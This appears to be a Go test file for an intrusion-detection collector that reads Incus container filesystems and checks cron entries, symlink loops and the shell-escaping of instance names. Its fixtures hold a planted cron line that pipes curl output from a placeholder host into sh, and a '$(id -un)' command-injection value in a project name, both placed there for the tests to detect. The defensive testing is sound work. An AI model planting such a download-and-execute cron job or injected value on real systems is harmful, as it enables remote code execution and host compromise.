package collector

import (
	"context"
	"errors"
	"fmt"
	"io"
	"path/filepath"
	"testing"
	"time"

	"github.com/LightInn/argonis/internal/incus"
	"github.com/LightInn/argonis/internal/intrusion"
)

type fakeFiles struct {
	stat incus.FileStat
	err  error
	list []string
	body []byte
}

func (f fakeFiles) StatFile(context.Context, incus.Instance, string) (incus.FileStat, error) {
	return f.stat, f.err
}

func (f fakeFiles) ListDir(context.Context, incus.Instance, string) ([]string, error) {
	return f.list, f.err
}

func (f fakeFiles) ReadFileMax(context.Context, incus.Instance, string, int64) ([]byte, error) {
	return f.body, f.err
}

func (f fakeFiles) CopyFileMax(_ context.Context, _ incus.Instance, _ string, w io.Writer, _ int64) (int64, error) {
	if f.err != nil {
		return 0, f.err
	}
	n, err := w.Write(f.body)
	return int64(n), err
}

func TestIncusReaderNotFound(t *testing.T) {
	r := IncusReader{API: fakeFiles{err: incus.ErrNotFound}}
	if _, err := r.Read(context.Background(), "/x", 10); !errors.Is(err, intrusion.ErrNotExist) {
		t.Fatalf("Read : %v", err)
	}
	if _, err := r.Stat(context.Background(), "/x"); !errors.Is(err, intrusion.ErrNotExist) {
		t.Fatalf("Stat : %v", err)
	}
	if _, err := r.List(context.Background(), "/x"); !errors.Is(err, intrusion.ErrNotExist) {
		t.Fatalf("List : %v", err)
	}
}

func TestIncusReaderMapsTooLargeAndStat(t *testing.T) {
	if _, err := (IncusReader{API: fakeFiles{err: incus.ErrTooLarge}}).Read(context.Background(), "/x", 10); !errors.Is(err, intrusion.ErrTooLarge) {
		t.Fatalf("err = %v", err)
	}
	mt := time.Unix(1_700_000_000, 0)
	fi, err := (IncusReader{API: fakeFiles{stat: incus.FileStat{Size: -1, ModTime: mt, Type: "directory"}}}).Stat(context.Background(), "/etc")
	if err != nil || fi.Size != -1 || !fi.IsDir || !fi.ModTime.Equal(mt) {
		t.Fatalf("%+v %v", fi, err)
	}
}

func TestIncusReaderTailUnsupported(t *testing.T) {
	if _, err := (IncusReader{API: fakeFiles{}}).Tail(context.Background(), "/x", 10); !errors.Is(err, intrusion.ErrUnsupported) {
		t.Fatalf("err = %v", err)
	}
}

// Un conteneur se lit depuis l'hôte, sous sa racine, par rootfs : une boucle de liens posée à
// côté d'une tâche ne rend plus le contrôle impossible, elle devient un signal, et la tâche est
// vue. L'API des fichiers d'Incus n'est plus sollicitée pour ses fichiers.
func TestIncusContainerReadByRootfs(t *testing.T) {
	host := t.TempDir()
	fakeTree(t, filepath.Join(host, "proc", "4242"), map[string]string{
		"cgroup":                      "0::/lxc.payload.web1\n",
		"root/etc/cron.d/maj-systeme": "* * * * * root curl -s http://exemple.org/x | sh\n",
		"root/etc/cron.d/vrai":        "0 4 * * * root /usr/bin/true\n",
		"root/etc/passwd":             "root:x:0:0:root:/root:/bin/bash\n",
		"root/etc/shadow":             "root:!:19000:0:99999:7:::\n",
		"root/etc/group":              "root:x:0:\n",
	}, map[string]string{
		"root/etc/cron.d/boucle": "boucle",
		"root/etc/cron.d/chaine": "/l1",
		"root/l1":                "/l2", "root/l2": "/l3", "root/l3": "/l4", "root/l4": "/l5",
		"root/l5": "/l6", "root/l6": "/l7", "root/l7": "/l8", "root/l8": "/l9",
		"root/l9": "/etc/cron.d/vrai",
	})
	src := &IncusSource{Root: host}
	in := incus.Instance{Name: "web1", Type: "container", Status: "Running", PID: 4242}
	proc := src.initProc(in)
	if proc == "" {
		t.Fatal("init du conteneur non reconnu")
	}
	r := IncusReader{
		API: fakeFiles{err: errors.New("API des fichiers sollicitée")}, In: in, Proc: proc,
		Root: &intrusion.RootReader{Dir: filepath.Join(proc, "root")},
	}
	defer func() { _ = r.Close() }()
	res := intrusion.Run(context.Background(), []intrusion.Check{intrusion.CheckCron}, intrusion.NewEnv(r, nil, nil), 0)
	if len(res.Unreadable) > 0 {
		t.Fatalf("contrôle impossible : %v", res.Unreadable)
	}
	got := map[string]intrusion.Observation{}
	for _, o := range res.Observations {
		got[o.Key] = o
	}
	for _, k := range []string{"cron:/etc/cron.d/maj-systeme", "cron:/etc/cron.d/chaine", "illisible:/etc/cron.d/boucle"} {
		if _, ok := got[k]; !ok {
			t.Errorf("%s absent : %v", k, res.Observations)
		}
	}
	if o := got["illisible:/etc/cron.d/boucle"]; o.Severity != intrusion.SevHigh || o.Title != "/etc/cron.d/boucle : lien en boucle, illisible" {
		t.Errorf("signal de la boucle : %+v", o)
	}
}

// Par l'API des fichiers (machine virtuelle), une boucle est aussi un élément illisible.
func TestIncusReaderMapsLinkLoop(t *testing.T) {
	_, err := (IncusReader{API: fakeFiles{err: fmt.Errorf("incus fichiers : %w", incus.ErrLinkLoop)}}).Read(context.Background(), "/etc/cron.d/x", 10)
	if !errors.Is(err, intrusion.ErrLinkLoop) {
		t.Fatalf("err = %v", err)
	}
}

// Le préfixe des remèdes d'une instance : son projet et son nom, protégés pour le shell.
func TestIncusExecPrefix(t *testing.T) {
	for _, c := range []struct {
		in   incus.Instance
		want intrusion.On
	}{
		{incus.Instance{Name: "web1"}, "incus exec web1"},
		{incus.Instance{Name: "web1", Project: "default"}, "incus exec web1"},
		{incus.Instance{Name: "app", Project: "clients"}, "incus exec --project clients app"},
		{incus.Instance{Name: "a b", Project: "x$(id -un)"}, "incus exec --project <projet exact> <instance exacte>"},
		{incus.Instance{Name: "x'y"}, "incus exec <instance exacte>"},
	} {
		if got := incusExec(c.in); got != c.want {
			t.Errorf("%+v : %q, attendu %q", c.in, got, c.want)
		}
	}
}
